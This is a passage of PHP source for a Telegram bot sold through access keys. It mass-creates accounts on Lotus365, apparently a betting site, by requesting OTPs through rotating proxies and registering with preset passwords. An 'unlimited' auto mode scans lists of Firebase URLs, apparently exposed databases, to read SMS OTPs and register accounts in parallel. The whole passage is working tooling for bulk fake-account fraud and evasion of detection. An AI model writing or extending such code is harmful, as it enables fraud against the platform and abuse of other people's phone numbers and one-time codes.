        $lines[] = "• " . $code . " → " . $status;
    }
    send_premium($chat_id, [
        ['📋', null], [" ACTIVE KEYS (" . count($clean) . ")\n\n", null],
        [implode("\n", array_slice($lines, 0, 25)), null],
    ], mainMenuKeyboard($uid));
}

function handleAdminDelKeyStart($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_del_key']);
    send_premium($chat_id, [
        ['🗑️', null], [" DELETE ACCESS KEY\n\n", null],
        [" JIS KEY KO DELETE KARNA HAI USKA NAAM BHEJEIN.", null],
    ], cancelKeyboard());
}

function handleAdminDelKeyInput($uid, $chat_id, $text) {
    $code = strtoupper(trim($text));
    $ok = deleteAccessKey($code);
    clearState($uid);
    if ($ok) {
        send_premium($chat_id, [['✅', null], [" KEY DELETED: ", null], [$code, null, 'code']], mainMenuKeyboard($uid));
    } else {
        send_premium($chat_id, [['❌', null], [" KEY NOT FOUND: ", null], [$code, null, 'code']], mainMenuKeyboard($uid));
    }
}

function handleMyAccounts($uid, $chat_id) {
    $count = getAccountCount($uid);
    $activePass = getUserCustomPassword($uid);
    if ($count === 0) {
        send_premium($chat_id, [
            ['❌', null], [" NO ACCOUNTS YET\n\n", null],
            ['🚀', null], [" CREATE YOUR FIRST ACCOUNT", null],
        ], mainMenuKeyboard($uid));
        return;
    }
    $f = accountsFile($uid);
    $passNote = $activePass !== '' ? ("\nCustom Password: <code>" . htmlspecialchars($activePass, ENT_QUOTES, 'UTF-8') . "</code>") : "";
    sendDocument($chat_id, $f, "📁 <b>Your Lotus365 Accounts ($count)</b>\n\nFormat: <b>Only Phone Numbers</b>" . $passNote);
}

function handleCreateStart($uid, $chat_id) {
    $activePass = getUserCustomPassword($uid);
    if ($activePass === '') {
        send_premium($chat_id, [['❌', null], [' PEHLE CUSTOM PASSWORD SET KAREIN (ACC -> CUSTOM PASS).', null]], mainMenuKeyboard($uid));
        return;
    }
    setState($uid, ['step'=>'awaiting_phone']);
    send_premium($chat_id, [
        ['🚀', null], [" CREATE LOTUS365 ACCOUNT\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ['📱', null], [" SEND YOUR 10-DIGIT PHONE NUMBER:\n\n", null],
        ['⭐', null], [" EXAMPLE: ", null], ['9876543210', null, 'code'],
        ["\n\n🔑 CUSTOM PASS: ", null], [$activePass, null, 'code'],
    ], cancelKeyboard());
}

function handlePhoneInput($uid, $chat_id, $phone) {
    $phone = preg_replace('/\D/', '', $phone);
    if (!preg_match('/^[6-9]\d{9}$/', $phone)) {
        send_premium($chat_id, [['❌', null], [' INVALID NUMBER. SEND 10 DIGIT:', null]], cancelKeyboard());
        return;
    }
    if (isPhoneRegistered($uid, $phone)) {
        send_premium($chat_id, [
            ['⚠️', null], [" ALREADY REGISTERED\n\n", null],
            [" THIS NUMBER IS ALREADY IN YOUR ACCOUNTS FILE.", null]
        ], mainMenuKeyboard($uid));
        clearState($uid);
        return;
    }

    send_premium($chat_id, [['⏳', null], [" SENDING OTP...", null]]);

    $px = getNextProxyFromPool();
    $ch = buildLotusSendOtpHandle($phone, $px);
    $r = curl_exec($ch); $code = curl_getinfo($ch, CURLINFO_HTTP_CODE); curl_close($ch);
    $j = json_decode($r, true);

    if ($code != 200 || empty($j['success'])) {
        send_premium($chat_id, [['❌', null], [' OTP SEND FAILED. TRY AGAIN.', null]], mainMenuKeyboard($uid));
        clearState($uid);
        return;
    }
    setState($uid, ['step'=>'awaiting_otp', 'phone'=>$phone, 'proxy'=>$px]);
    send_premium($chat_id, [
        ['✅', null], [" OTP SENT TO ", null], ['+91' . $phone, null, 'code'],
        ["\n\n⭐ ", null], [" ENTER OTP FROM SMS:\n", null],
        [' FORMAT: "Your OTP is XXXX"', null],
    ], cancelKeyboard());
}

function handleOtpInput($uid, $chat_id, $otp) {
    $state = getState($uid);
    if (!$state || empty($state['phone'])) {
        send_premium($chat_id, [['SESSION EXPIRED.', null]], mainMenuKeyboard($uid)); return;
    }
    $otp = preg_replace('/\D/', '', $otp);
    if (!preg_match('/^\d{4,6}$/', $otp)) {
        send_premium($chat_id, [['❌', null], [' INVALID OTP. SEND 4-6 DIGITS.', null]], cancelKeyboard());
        return;
    }
    $phone = $state['phone'];
    $px = $state['proxy'] ?? getNextProxyFromPool();
    $pxLabel = formatProxyLabelForLog($px);
    $activePass = getUserCustomPassword($uid);
    if ($activePass === '') {
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' CUSTOM PASSWORD SET NAHI HAI.', null]], mainMenuKeyboard($uid));
        return;
    }
    send_premium($chat_id, [['🔄', null], [" REGISTERING...", null]]);

    $ch = buildLotusRegisterHandle($phone, $otp, $activePass, $px);
    $r = curl_exec($ch); $code = curl_getinfo($ch, CURLINFO_HTTP_CODE); curl_close($ch);
    $j = json_decode($r, true);
    $userId = $j['data']['userid'] ?? null;

    clearState($uid);

    if (!empty($userId)) {
        saveAccount($uid, $phone, $userId);
        recordIdProxyLogin($uid, $phone, $px);
        logAccount($phone, $userId, $uid, $activePass, $pxLabel);
        $ac = getAccountCount($uid);
        send_premium($chat_id, [
            ['✅', null], [" ACCOUNT CREATED!\n\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['📱', null], [" PHONE: ", null], [$phone, null, 'code'], ["\n", null],
            ['🔑', null], [" PASSWORD: ", null], [$activePass, null, 'code'], ["\n", null],
            ['🌐', null], [" IP: ", null], [$pxLabel, null, 'code'], ["\n", null],
            ['🆔', null], [" USER ID: ", null], [$userId, null, 'code'], ["\n", null],
            ["━━━━━━━━━━━━━━━━━━\n\n", null],
            ['💼', null], [" TOTAL ACCOUNTS: $ac\n\n", null],
            ['👇', null], [" USE 'MY ACCOUNTS' TO DOWNLOAD THE FILE (CONTAINS ONLY PHONE NUMBERS)", null],
        ], mainMenuKeyboard($uid));
    } else {
        send_premium($chat_id, [
            ['❌', null], [" REGISTRATION FAILED\n\n", null],
            [' WRONG OTP OR EXPIRED. TRY /create AGAIN.', null]
        ], mainMenuKeyboard($uid));
    }
}

function handleAutoStart($uid, $chat_id) {
    $activePass = getUserCustomPassword($uid);
    if ($activePass === '') {
        send_premium($chat_id, [['❌', null], [' PEHLE CUSTOM PASSWORD SET KAREIN (ACC -> CUSTOM PASS).', null]], mainMenuKeyboard($uid));
        return;
    }
    setState($uid, ['step'=>'awaiting_fb_url']);
    send_premium($chat_id, [
        ['⚙️', null], [" LOTUS365 AUTO REGISTER (UNLIMITED)\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ['❓', null], [" HOW IT WORKS:\n", null],
        ["1. SEND .TXT FILE (1K+ URLs OK) OR PASTE LINKS\n2. BOT SCANS ALL FIREBASE FAST (PARALLEL)\n3. SENDS OTP (PARALLEL, UNLIMITED)\n4. READS OTP & REGISTERS FAST\n\n", null],
        ['🔗', null], [" SEND FIREBASE FILE OR PASTE URLs:", null],
    ], cancelKeyboard());
}

function startAutoScanWithUrls($uid, $chat_id, $valid_urls) {
    clearState($uid);
    $scan = send_premium($chat_id, [
        ['🔍', null], [" FAST SCANNING " . count($valid_urls) . " FIREBASE...\n\n", null],
        ["📌 URL: 0/" . count($valid_urls) . " | ⏱ 0s\n", null]
    ]);
    $scan_msg_id = $scan['result']['message_id'] ?? null;
    runAutoFlow($uid, $chat_id, $valid_urls, $scan_msg_id);
}

function handleFbUrlInput($uid, $chat_id, $text) {
    $valid_urls = extractFirebaseUrlsFromText($text);
    if (empty($valid_urls)) {
        send_premium($chat_id, [['❌', null], [' INVALID FIREBASE URL. SEND FILE OR RETRY:', null]], cancelKeyboard());
        return;
    }
    startAutoScanWithUrls($uid, $chat_id, $valid_urls);
}

function handleFbFileInput($uid, $chat_id, $fileId) {
    send_premium($chat_id, [['📄', null], [" READING FILE & EXTRACTING FIREBASE URLs...", null]]);
    $valid_urls = extractFirebaseUrlsFromFile($fileId);
    if ($valid_urls === null) {
        send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
        return;
    }
    if (empty($valid_urls)) {
        send_premium($chat_id, [['❌', null], [' NO VALID FIREBASE URLs FOUND IN FILE.', null]], cancelKeyboard());
        return;
    }
    startAutoScanWithUrls($uid, $chat_id, $valid_urls);
}
